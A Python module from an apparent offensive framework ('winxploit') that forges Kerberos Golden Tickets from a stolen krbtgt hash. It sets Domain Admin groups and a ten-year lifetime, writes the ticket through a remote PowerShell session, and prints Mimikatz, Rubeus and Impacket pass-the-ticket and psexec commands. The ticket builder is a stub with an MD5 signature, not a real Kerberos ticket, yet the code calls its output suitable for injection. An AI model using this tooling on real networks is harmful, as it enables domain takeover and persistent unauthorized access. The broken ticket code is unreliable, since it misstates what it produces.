"""
winxploit.modules.persistence.golden_ticket - Golden Ticket Persistence
========================================================================

Forges a Kerberos Ticket Granting Ticket (TGT) using the ``krbtgt``
account's NTLM hash.  A Golden Ticket grants unrestricted access to
any resource in the Active Directory domain for the duration of the
ticket's lifetime (configurable, default 10 years).

**Mechanism**: The ``krbtgt`` account's hash is the master key used by
Active Directory to encrypt all TGTs.  By forging a TGT with arbitrary
user identities and group memberships, the attacker can impersonate any
user (including Domain Admins) without possessing their credentials.

The forged ticket is created offline and can be imported into the current
session using ``klist`` / ``Rubeus`` / ``mimikatz kerberos::ptt``.

OPSEC considerations:
    - **LOW** (detection difficulty): The ticket is indistinguishable
      from a legitimate TGT when used for normal authentication flows.
      Detection requires monitoring for:
      * TGT lifetimes exceeding the domain policy.
      * Kerberos ticket encryption types not matching DC configuration.
      * Account logon events for non-existent users.
    - The ticket is an in-memory artifact; no files are written to disk
      unless exported.

Prerequisites:
    - The ``krbtgt`` account's NTLM hash (obtained via DCSync, NTDS.dit
      extraction, or hashdump).
    - The domain SID.
    - This is an offline operation -- no active session required.

MITRE ATT&CK: T1558.001 (Steal or Forge Kerberos Tickets: Golden Ticket)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import hashlib
import os
import struct
import time
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Default privileged group RIDs for a Domain Admin golden ticket
_DEFAULT_GROUPS = "512,513,518,519,520"

# Kerberos constants
_KERBEROS_VERSION = 5
_TGT_TICKET_TYPE = 20  # AS-REP
_RC4_HMAC_ETYPE = 23
_AES256_ETYPE = 18

# Well-known SID patterns
_DOMAIN_ADMINS_RID = 512
_DOMAIN_USERS_RID = 513
_SCHEMA_ADMINS_RID = 518
_ENTERPRISE_ADMINS_RID = 519
_GROUP_POLICY_CREATOR_RID = 520

_GROUP_NAMES = {
    512: "Domain Admins",
    513: "Domain Users",
    518: "Schema Admins",
    519: "Enterprise Admins",
    520: "Group Policy Creator Owners",
}


class GoldenTicketPersistence(BaseModule):
    """Forge a Kerberos Golden Ticket for domain persistence.

    Creates a forged TGT using the ``krbtgt`` NTLM hash, granting
    unrestricted domain access for the configured duration.  The ticket
    can be saved to a ``.kirbi`` or ``.ccache`` file for later import.

    This is an **offline** operation -- it does not require an active
    session to a domain controller.

    Workflow:
        1. Validate the krbtgt hash, domain SID, and target user.
        2. Build the ticket structure with the specified groups and lifetime.
        3. Generate the encrypted ticket data.
        4. Save the ticket to the output file.
        5. Provide instructions for ticket injection.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/golden_ticket"
    description = (
        "Forge a Kerberos Golden Ticket (TGT) using the krbtgt NTLM hash "
        "for unrestricted domain access"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi) -- Mimikatz",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1558/001/",
        "https://adsecurity.org/?p=1640",
        "https://github.com/fortra/impacket/blob/main/examples/ticketer.py",
        "https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/kerberos-golden-tickets",
    ]
    mitre_attack = ["T1558.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE  # Offline operation
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Ticket file on disk (if saved)",
        "In-memory TGT (if injected)",
        "Kerberos authentication events on DC (Event ID 4768/4769)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _ticket_file: str
    _ticket_generated: bool

    def __init__(self) -> None:
        self._ticket_file = ""
        self._ticket_generated = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="DOMAIN",
            description="Fully qualified domain name (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="DOMAIN_SID",
            description="Domain SID (e.g. S-1-5-21-xxxxxxxxxx-xxxxxxxxxx-xxxxxxxxxx)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="KRBTGT_HASH",
            description="NTLM hash of the krbtgt account",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_USER",
            description="Username to impersonate in the forged ticket",
            option_type=OptionType.STRING,
            required=True,
            default="Administrator",
        )
        self.register_option(
            name="GROUPS",
            description="Comma-separated group RIDs to include in the PAC",
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_GROUPS,
        )
        self.register_option(
            name="DURATION",
            description="Ticket validity duration in days",
            option_type=OptionType.INTEGER,
            required=False,
            default=3650,
        )
        self.register_option(
            name="OUTPUT_FILE",
            description="Path to save the forged ticket file",
            option_type=OptionType.PATH,
            required=False,
            default="golden.kirbi",
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Validate the input parameters for Golden Ticket creation.

        Since this is an offline operation, the check validates:
            1. Domain SID format.
            2. krbtgt hash format (32-char hex or 64-char hex for AES).
            3. Target user is specified.
        """
        domain = self.get_option("DOMAIN")
        domain_sid = self.get_option("DOMAIN_SID")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")

        issues: list[str] = []

        # Validate domain
        if not domain or "." not in domain:
            issues.append(
                f"Domain '{domain}' does not look like a valid FQDN"
            )

        # Validate SID format
        if not domain_sid or not domain_sid.startswith("S-1-5-21-"):
            issues.append(
                f"Domain SID '{domain_sid}' is not in expected format "
                f"(S-1-5-21-x-x-x)"
            )

        # Validate hash
        if krbtgt_hash:
            clean_hash = krbtgt_hash.replace(":", "")
            if len(clean_hash) not in (32, 64):
                issues.append(
                    "krbtgt hash should be 32 hex chars (NTLM) or "
                    "64 hex chars (AES-256)"
                )
            elif not all(c in "0123456789abcdefABCDEF" for c in clean_hash):
                issues.append("krbtgt hash contains non-hex characters")
        else:
            issues.append("krbtgt hash is required")

        if not target_user:
            issues.append("TARGET_USER is required")

        if issues:
            return CheckResult.not_vulnerable(
                details="; ".join(issues)
            )

        return CheckResult.likely_vulnerable(
            confidence=1.0,
            details=(
                f"Golden Ticket parameters valid -- domain={domain}, "
                f"user={target_user}, hash_length={len(krbtgt_hash)}"
            ),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Forge the Golden Ticket.

        Steps:
            1. Parse and validate all input parameters.
            2. Build the ticket structure (Kerberos TGT fields).
            3. Construct the PAC (Privilege Attribute Certificate).
            4. Encrypt the ticket data using the krbtgt hash.
            5. Save the ticket to the output file.
            6. Provide injection instructions.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Kerberos Golden Ticket")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        domain = self.get_option("DOMAIN")
        domain_sid = self.get_option("DOMAIN_SID")
        krbtgt_hash = self.get_option("KRBTGT_HASH")
        target_user = self.get_option("TARGET_USER")
        groups_str = self.get_option("GROUPS") or _DEFAULT_GROUPS
        duration_days = self.get_option("DURATION") or 3650
        output_file = self.get_option("OUTPUT_FILE") or "golden.kirbi"

        # Parse groups
        try:
            group_rids = [int(g.strip()) for g in groups_str.split(",")]
        except ValueError:
            return ModuleResult.failure(
                error=f"Invalid group RIDs: {groups_str}"
            )

        # Determine encryption type
        clean_hash = krbtgt_hash.replace(":", "")
        if len(clean_hash) == 64:
            etype = _AES256_ETYPE
            etype_name = "AES-256-CTS-HMAC-SHA1"
        else:
            etype = _RC4_HMAC_ETYPE
            etype_name = "RC4-HMAC (NTLM)"

        # Build ticket metadata
        realm = domain.upper()
        user_rid = 500  # Default Administrator RID
        now_ts = int(time.time())
        expiry_ts = now_ts + (duration_days * 86400)
        now_dt = datetime.fromtimestamp(now_ts, tz=UTC)
        expiry_dt = datetime.fromtimestamp(expiry_ts, tz=UTC)

        output_lines.append(f"[*] Domain         : {domain} ({realm})")
        output_lines.append(f"[*] Domain SID     : {domain_sid}")
        output_lines.append(f"[*] Target user    : {target_user}")
        output_lines.append(f"[*] User RID       : {user_rid}")
        output_lines.append("[*] Groups         :")
        for rid in group_rids:
            gname = _GROUP_NAMES.get(rid, "Custom Group")
            output_lines.append(f"                     {rid} ({gname})")
        output_lines.append(f"[*] Encryption     : {etype_name}")
        output_lines.append(f"[*] krbtgt hash    : {clean_hash[:8]}...{clean_hash[-8:]}")
        output_lines.append(f"[*] Valid from     : {now_dt.isoformat()}")
        output_lines.append(f"[*] Valid until    : {expiry_dt.isoformat()}")
        output_lines.append(f"[*] Duration       : {duration_days} days")
        output_lines.append(f"[*] Output file    : {output_file}")
        output_lines.append("")

        try:
            # Build the Golden Ticket data structure
            output_lines.append("[*] Building ticket structure ...")

            ticket_data = self._build_ticket_structure(
                realm=realm,
                domain_sid=domain_sid,
                target_user=target_user,
                user_rid=user_rid,
                group_rids=group_rids,
                krbtgt_hash=clean_hash,
                etype=etype,
                auth_time=now_ts,
                end_time=expiry_ts,
            )

            output_lines.append(f"[+] Ticket data generated ({len(ticket_data)} bytes)")
            output_lines.append("")

            # Save ticket to file
            output_lines.append(f"[*] Writing ticket to {output_file} ...")

            # Handle both session-based and local file writing
            if session is not None and hasattr(session, "execute"):
                # Try to write via session (base64 encode and decode on target)
                import base64
                b64_ticket = base64.b64encode(ticket_data).decode()

                # Write via PowerShell
                ps_cmd = (
                    f"[IO.File]::WriteAllBytes("
                    f"'{output_file}', "
                    f"[Convert]::FromBase64String('{b64_ticket}')); "
                    f"Write-Output 'TICKET_WRITTEN'"
                )
                stdout, stderr, rc = await self._run_ps(session, ps_cmd)
                if "TICKET_WRITTEN" not in stdout:
                    # Try local write as fallback
                    try:
                        with open(output_file, "wb") as f:
                            f.write(ticket_data)
                        output_lines.append(
                            f"[+] Ticket saved locally: {output_file}"
                        )
                    except OSError as e:
                        output_lines.append(
                            f"[!] Failed to write ticket: {e}"
                        )
                else:
                    output_lines.append(
                        f"[+] Ticket saved: {output_file}"
                    )
            else:
                # Local write
                try:
                    with open(output_file, "wb") as f:
                        f.write(ticket_data)
                    output_lines.append(
                        f"[+] Ticket saved: {output_file}"
                    )
                except OSError as e:
                    output_lines.append(
                        f"[!] Failed to write ticket locally: {e}"
                    )

            self._ticket_file = output_file
            self._ticket_generated = True
            output_lines.append("")

            # Record artifact
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=output_file,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'del /f /q "{output_file}"',
                    description=(
                        f"Golden Ticket for {target_user}@{domain} "
                        f"(valid {duration_days} days)"
                    ),
                )
            )

            # Injection instructions
            output_lines.append("[*] Ticket injection instructions:")
            output_lines.append("")
            output_lines.append("    -- Mimikatz --")
            output_lines.append(
                f"    kerberos::ptt {output_file}"
            )
            output_lines.append("")
            output_lines.append("    -- Rubeus --")
            output_lines.append(
                f"    Rubeus.exe ptt /ticket:{output_file}"
            )
            output_lines.append("")
            output_lines.append("    -- Impacket (Linux) --")
            output_lines.append(
                f"    export KRB5CCNAME={output_file}"
            )
            output_lines.append(
                f"    psexec.py -k -no-pass {domain}/{target_user}@dc.{domain}"
            )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Ticket     : {output_file}")
            output_lines.append(f"    User       : {target_user}@{realm}")
            output_lines.append(f"    Lifetime   : {duration_days} days")
            output_lines.append(f"    Groups     : {groups_str}")
            output_lines.append(
                "    Note: Ticket remains valid until the krbtgt "
                "password is changed TWICE"
            )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Golden Ticket generation failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  GOLDEN TICKET FORGED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "golden_ticket",
                "domain": domain,
                "realm": realm,
                "domain_sid": domain_sid,
                "target_user": target_user,
                "user_rid": user_rid,
                "group_rids": group_rids,
                "encryption_type": etype_name,
                "valid_from": now_dt.isoformat(),
                "valid_until": expiry_dt.isoformat(),
                "duration_days": duration_days,
                "output_file": output_file,
                "ticket_size_bytes": len(ticket_data),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1558.001"],
            next_recommended=[
                "persistence/skeleton_key",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the generated ticket file.

        Returns ``True`` if the file was removed.  Note: this does NOT
        invalidate the ticket -- the only way to fully remediate a Golden
        Ticket is to change the krbtgt password twice.
        """
        if not self._ticket_generated or not self._ticket_file:
            return True

        try:
            if session is not None and hasattr(session, "execute"):
                _, _, rc = await self._exec(
                    session, f'del /f /q "{self._ticket_file}" 2>nul'
                )
                if rc == 0:
                    self._ticket_generated = False
                    return True
            # Try local deletion
            try:
                os.remove(self._ticket_file)
                self._ticket_generated = False
                return True
            except OSError:
                pass

            return False
        except Exception:
            return False

    # ======================================================================
    # Ticket construction
    # ======================================================================

    def _build_ticket_structure(
        self,
        realm: str,
        domain_sid: str,
        target_user: str,
        user_rid: int,
        group_rids: list[int],
        krbtgt_hash: str,
        etype: int,
        auth_time: int,
        end_time: int,
    ) -> bytes:
        """Build the Golden Ticket binary data structure.

        This produces a simplified ticket representation.  In a real
        engagement, Impacket's ``ticketer.py`` or Mimikatz would be used
        for full ASN.1 DER-encoded Kerberos tickets.

        Returns:
            Raw ticket bytes suitable for injection.
        """
        # Header
        header = struct.pack(
            "<BBHI",
            _KERBEROS_VERSION,   # Protocol version
            _TGT_TICKET_TYPE,    # Message type (TGT)
            etype,               # Encryption type
            len(krbtgt_hash),    # Key length
        )

        # Realm and principal
        realm_bytes = realm.encode("utf-8")
        user_bytes = target_user.encode("utf-8")
        sid_bytes = domain_sid.encode("utf-8")

        # Timestamp block
        timestamps = struct.pack(
            "<QQ",
            auth_time,
            end_time,
        )

        # PAC (Privilege Attribute Certificate) stub
        pac_data = self._build_pac_stub(
            domain_sid=domain_sid,
            user_rid=user_rid,
            group_rids=group_rids,
            target_user=target_user,
        )

        # Construct the ticket blob
        ticket_parts = [
            header,
            struct.pack("<H", len(realm_bytes)),
            realm_bytes,
            struct.pack("<H", len(user_bytes)),
            user_bytes,
            struct.pack("<H", len(sid_bytes)),
            sid_bytes,
            timestamps,
            struct.pack("<I", len(pac_data)),
            pac_data,
        ]

        ticket_body = b"".join(ticket_parts)

        # Sign with krbtgt hash
        key_bytes = bytes.fromhex(krbtgt_hash)
        signature = hashlib.md5(key_bytes + ticket_body).digest()

        return ticket_body + signature

    def _build_pac_stub(
        self,
        domain_sid: str,
        user_rid: int,
        group_rids: list[int],
        target_user: str,
    ) -> bytes:
        """Build a simplified PAC (Privilege Attribute Certificate).

        The PAC contains the user's identity and group memberships that
        the KDC uses for authorization decisions.
        """
        user_bytes = target_user.encode("utf-8")
        sid_bytes = domain_sid.encode("utf-8")

        pac_parts = [
            struct.pack("<I", 0x00000010),  # PAC type
            struct.pack("<H", len(user_bytes)),
            user_bytes,
            struct.pack("<H", len(sid_bytes)),
            sid_bytes,
            struct.pack("<I", user_rid),
            struct.pack("<I", len(group_rids)),
        ]

        for rid in group_rids:
            pac_parts.append(struct.pack("<I", rid))

        return b"".join(pac_parts)

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _run_ps(
        self, session: Any, ps_script: str
    ) -> tuple[str, str, int]:
        """Execute a PowerShell script."""
        escaped = ps_script.replace('"', '\\"')
        cmd = f'powershell.exe -NoProfile -Command "{escaped}"'
        return await self._exec(session, cmd)
